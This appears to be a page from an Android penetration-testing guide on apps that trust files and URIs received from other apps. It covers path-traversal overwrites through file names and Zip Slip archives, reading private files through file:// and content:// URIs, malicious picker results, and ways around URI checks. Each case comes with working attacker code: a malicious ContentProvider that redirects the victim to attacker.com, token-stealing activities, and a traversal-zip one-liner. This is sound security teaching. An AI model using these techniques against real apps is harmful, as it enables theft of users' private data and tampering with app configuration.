---
title: "Untrusted files and URIs"
---

> **Note**: this section requires a full understanding of [Intent attack surface](intent attack surface.html) and [Content providers](content providers.html).

## Overview

Apps often receive files from other apps: a shared document, an image selected from the gallery, an archive to import. Usually the app doesn't receive the file itself, but a URI that says where to find it.

The point is that everything about that file is chosen by the sender: where the URI points, the file name and the content. The receiving app, however, opens and saves the file with its own privileges. If it trusts these values, we can make it read or write files that only the app can access.

When you analyze an app, first look for the places where a URI can enter:

* Exported components, for example an activity that handles actions like `SEND` or `VIEW`.
* `onActivityResult()`, when the app asks another app for a file. The activity that receives the result can also be non-exported.

The code that opens the URI can be in a non-exported component too: an exported activity may receive the URI and pass it on. So if you find an interesting `openInputStream()`, go back through the code to see who provides the URI.

Then follow the URI and ask yourself two questions:

* When the file is saved, who decides the path?
* When the file is opened, where does its content go?

---

## Vulnerabilities

### Overwrite a private file through the file name

Let's say that the app `com.example.victim` has the following activity:

```xml
<activity
    android:name="com.example.victim.ImportActivity"
    android:exported="true">
    <intent-filter>
        <action android:name="android.intent.action.SEND"/>
        <category android:name="android.intent.category.DEFAULT"/>
        <data android:mimeType="*/*"/>
    </intent-filter>
</activity>
```

```java
public class ImportActivity extends Activity {
    @Override
    protected void onCreate(Bundle bundle) {
        super.onCreate(bundle);
        Uri uri = getIntent().getParcelableExtra(Intent.EXTRA_STREAM);
        try (Cursor cursor = getContentResolver().query(uri, null, null, null, null)) {
            cursor.moveToFirst();
            String name = cursor.getString(cursor.getColumnIndexOrThrow("_display_name"));
            File file = new File(getCacheDir(), name);
            try (InputStream in = getContentResolver().openInputStream(uri);
                 OutputStream out = new FileOutputStream(file)) {
                FileUtils.copy(in, out);
            }
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
        finish();
    }
}
```

The app retrieves the URI, asks the sender for the file name and saves the content in its cache directory. The key line is `new File(getCacheDir(), name)`: the name comes from our app, so if it contains `../` the file is written outside the cache directory.

Now we need a file worth overwriting. Look in `/data/data/com.example.victim/` for something that changes the behavior of the app, for example the shared preferences. Let's say that `shared_prefs/config.xml` contains the URL of the server.

To exploit it, we create a content provider that controls both values:

* `query()` returns the file name. We don't need a database: a `MatrixCursor` is a table in memory.
* `openFile()` returns the content. We don't need a real file either: with `ParcelFileDescriptor.createPipe()` we can send the content directly from memory.

```xml
<provider
    android:name=".MaliciousProvider"
    android:authorities="com.example.attacker"
    android:exported="true" />
```

```java
public class MaliciousProvider extends ContentProvider {
    @Override
    public Cursor query(Uri uri, String[] projection, String selection, String[] selectionArgs, String sortOrder) {
        MatrixCursor cursor = new MatrixCursor(new String[]{"_display_name"});
        cursor.addRow(new Object[]{"../shared_prefs/config.xml"});
        return cursor;
    }

    @Override
    public ParcelFileDescriptor openFile(Uri uri, String mode) throws FileNotFoundException {
        try {
            ParcelFileDescriptor[] pipe = ParcelFileDescriptor.createPipe();
            new Thread(() -> {
                try (OutputStream out = new ParcelFileDescriptor.AutoCloseOutputStream(pipe[1])) {
                    out.write("<map><string name=\"server\">https://attacker.com</string></map>".getBytes());
                } catch (IOException e) {
                    Log.e("MaliciousProvider", "Error writing the content", e);
                }
            }).start();
            return pipe[0];
        } catch (IOException e) {
            throw new FileNotFoundException(e.getMessage());
        }
    }

    // The other methods can be left empty
}
```

Then we send the URI to the victim:

```java
Uri uri = Uri.parse("content://com.example.attacker/file");
Intent intent = new Intent();
intent.setComponent(new ComponentName(
        "com.example.victim",
        "com.example.victim.ImportActivity"
));
intent.setAction(Intent.ACTION_SEND); // Android also gives the victim access to the URI in EXTRA_STREAM
intent.putExtra(Intent.EXTRA_STREAM, uri);
startActivity(intent);
```

The next time the process of the app starts, it uses our server.

> **Note**: sometimes the app takes the name directly from the URI with `getLastPathSegment()`. This method decodes `%2F`, so `content://com.example.attacker/..%2Fshared_prefs%2Fconfig.xml` has the same effect.

### Read a private file through the URI

Let's say that the app `com.example.victim` has the following activity:

```xml
<activity
    android:name="com.example.victim.EditActivity"
    android:exported="true"/>
<provider
    android:name="com.example.victim.FilesProvider"
    android:authorities="com.example.victim.files"
    android:exported="false"
    android:grantUriPermissions="true"/>
```

```java
public class EditActivity extends Activity {
    @Override
    protected void onCreate(Bundle bundle) {
        super.onCreate(bundle);
        Uri uri = getIntent().getData();
        File file = new File(getCacheDir(), "edited");
        try (InputStream in = getContentResolver().openInputStream(uri);
             OutputStream out = new FileOutputStream(file)) {
            FileUtils.copy(in, out);   // here the app would edit the file
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
        Intent result = new Intent();
        result.setData(Uri.parse("content://com.example.victim.files/cache/edited"));
        result.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
        setResult(RESULT_OK, result);
        finish();
    }
}
```

The app opens the file we send, edits it and gives us back the result. The key line is `openInputStream(uri)`, because [it accepts not only `content://` but also `file://`](https://cs.android.com/android/platform/superproject/+/android-16.0.0_r1:frameworks/base/core/java/android/content/ContentResolver.java;l=1511-1537). The file is opened by the victim, so we can point the URI to one of its private files and wait for the result:

```java
public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle bundle) {
        super.onCreate(bundle);
        // Without this line, Android stops us from sending a file:// URI
        StrictMode.setVmPolicy(new StrictMode.VmPolicy.Builder().build());

        Intent intent = new Intent();
        intent.setComponent(new ComponentName(
                "com.example.victim",
                "com.example.victim.EditActivity"
        ));
        intent.setData(Uri.parse("file:///data/data/com.example.victim/files/token.txt"));
        startActivityForResult(intent, 1);
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        try (InputStream in = getContentResolver().openInputStream(data.getData())) {
            Log.d("Token", new BufferedReader(new InputStreamReader(in)).readLine());
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
    }
}
```

We can do the same with the providers of the victim, even with `android:exported="false"`. In this case the request comes from the victim itself, so it is allowed: `content://com.example.victim.files/files/token.txt`.

Opening the file is only half of the attack: we also need a way to get the content. Here it's the result of the activity, but it can be an upload, a message or a copy in a shared folder.

If the app checks the URI, try to write the same path in another way:

* If `file:///data/data/<package>/` is blocked, use `file:///data/user/0/<package>/`.
* If `file://` is blocked, use `content://` with a provider of the victim.
* If the authority of the provider is blocked, use `content://0@com.example.victim.files/files/token.txt`. `0` is the ID of the main Android user, and [Android removes this part](https://cs.android.com/android/platform/superproject/+/android-16.0.0_r1:frameworks/base/core/java/android/content/ContentProvider.java;l=2871-2875) before looking for the provider. This works if the app compares `getAuthority()`, which returns `0@com.example.victim.files`. The correct check uses `getHost()`, which returns only `com.example.victim.files`.

### Return a malicious URI from a picker

In the previous case we started the activity of the victim. The same problem exists in the opposite direction, when the victim asks for a file:

```java
Intent intent = new Intent(Intent.ACTION_PICK);
intent.setType("image/*");
startActivityForResult(intent, 1);
```

This is an implicit intent, so any app can answer. We just need to register an activity for the same action:

```xml
<activity
    android:name=".PickerActivity"
    android:exported="true">
    <intent-filter>
        <action android:name="android.intent.action.PICK" />
        <category android:name="android.intent.category.DEFAULT" />
        <data android:mimeType="image/*" />
    </intent-filter>
</activity>
```

When the user selects our app from the list, instead of an image we return a private file of the victim:

```java
Intent result = new Intent();
result.setData(Uri.parse("file:///data/data/com.example.victim/files/token.txt"));
setResult(RESULT_OK, result);
finish();
```

If the victim uploads the image, for example as a profile picture, it uploads its own private file.

### Overwrite a private file through an archive (Zip Slip)

Some apps extract the archive they receive, for example to restore a backup or import a theme:

```java
ZipInputStream zip = new ZipInputStream(getContentResolver().openInputStream(uri));
ZipEntry entry;
while ((entry = zip.getNextEntry()) != null) {
    File file = new File(destination, entry.getName());
    try (OutputStream out = new FileOutputStream(file)) {
        FileUtils.copy(zip, out);
    }
}
```

This is the same problem as the first case, but the name is inside the archive. Each entry has its own name, and it can contain `../`. The number of `../` depends on the directory where the app extracts the files.

```sh
python3 -c "import zipfile; z = zipfile.ZipFile('evil.zip', 'w'); z.write('config.xml', '../../shared_prefs/config.xml'); z.close()"
```

**Requirements:**

* The app has `targetSdkVersion` < 34 or it's installed on Android 13 or lower. In the other cases, [Android throws a `ZipException`](https://developer.android.com/about/versions/14/behavior-changes-14#zip-path-traversal) if a name contains `..` or starts with `/`.
  * An app can disable this protection with `ZipPathValidator.clearCallback()`, so search for it in the code.
